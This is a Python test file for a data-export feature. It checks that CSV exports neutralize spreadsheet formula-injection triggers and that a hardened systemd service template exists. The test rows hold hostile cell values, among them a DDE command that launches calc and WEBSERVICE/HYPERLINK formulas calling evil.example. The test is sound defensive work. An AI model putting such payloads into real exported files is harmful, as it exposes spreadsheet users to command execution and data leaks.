import csv
from pathlib import Path
import zipfile

import routes_joshua_analyst as rja

WORKTREE_ROOT = Path(__file__).resolve().parents[2]


def test_csv_export_neutralizes_formula_triggers_while_preserving_negative_numbers_and_xlsx(tmp_path):
    """#373 (CONN-029): Neutralize =, +, -, @, \\t, \\r formula triggers in .csv while preserving negative numbers & .xlsx."""
    ws_dir = tmp_path / "agent-op_csv373"
    ws_dir.mkdir(parents=True)

    rows = [
        {
            "business_name": "=CMD|' /C calc'!A0",
            "address": "+SUM(1,1)",
            "city": "-1+1",
            "owner_name": "@WEBSERVICE(\"https://evil.example/x\")",
            "contact_phone": "\t=HYPERLINK(\"https://evil.example\")",
            "contact_email": "\r+cmd",
            "google_score": "-4.75",
            "seats": -120,
        }
    ]

    csv_meta = rja._export_rows_to_workspace(
        ws_dir=ws_dir,
        operator_id="op_csv373",
        raw_token="tok.sig",
        rows=rows,
        filename_stem="formula_guard",
        fmt="csv",
    )
    csv_file = ws_dir / csv_meta["relative_path"]
    with csv_file.open("r", encoding="utf-8", newline="") as fh:
        parsed = list(csv.DictReader(fh))
    assert len(parsed) == 1
    row = parsed[0]
    assert row["business_name"].startswith("'=")
    assert row["address"].startswith("'+")
    assert row["city"].startswith("'-1+1")
    assert row["owner_name"].startswith("'@")
    assert row["contact_phone"].startswith("'\t")
    assert row["contact_email"].startswith("'\r")
    # Plain negative numeric strings & numeric ints/floats MUST remain unprefixed
    assert row["google_score"] == "-4.75"
    assert row["seats"] == "-120"

    # XLSX inlineStr export preserves exact values without extra leading apostrophes
    xlsx_meta = rja._export_rows_to_workspace(
        ws_dir=ws_dir,
        operator_id="op_csv373",
        raw_token="tok.sig",
        rows=rows,
        filename_stem="formula_guard_xlsx",
        fmt="xlsx",
    )
    xlsx_file = ws_dir / xlsx_meta["relative_path"]
    with zipfile.ZipFile(xlsx_file, "r") as zf:
        sheet_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
    assert "'=CMD" not in sheet_xml
    assert "=CMD|" in sheet_xml


def test_mode_b_least_privilege_systemd_template_and_docs_exist():
    """#373 (CONN-029): Vendor-neutral hardened Mode B systemd unit template and deployment guide exist."""
    unit_file = WORKTREE_ROOT / "scripts" / "systemd" / "aim-connect-mode-b.service"
    doc_file = WORKTREE_ROOT / "docs" / "MODE_B_SYSTEMD_ISOLATION.md"
    assert unit_file.is_file(), "Missing scripts/systemd/aim-connect-mode-b.service"
    assert doc_file.is_file(), "Missing docs/MODE_B_SYSTEMD_ISOLATION.md"

    unit_txt = unit_file.read_text(encoding="utf-8")
    for directive in (
        "User=aim-analyst",
        "NoNewPrivileges=true",
        "PrivateTmp=true",
        "ProtectSystem=strict",
        "ProtectHome=tmpfs",
        "MemoryMax=2G",
        "CPUQuota=150%",
        "ReadWritePaths=",
        "ReadOnlyPaths=",
        "KillMode=process",
    ):
        assert directive in unit_txt, f"Missing {directive} in Mode B systemd template"
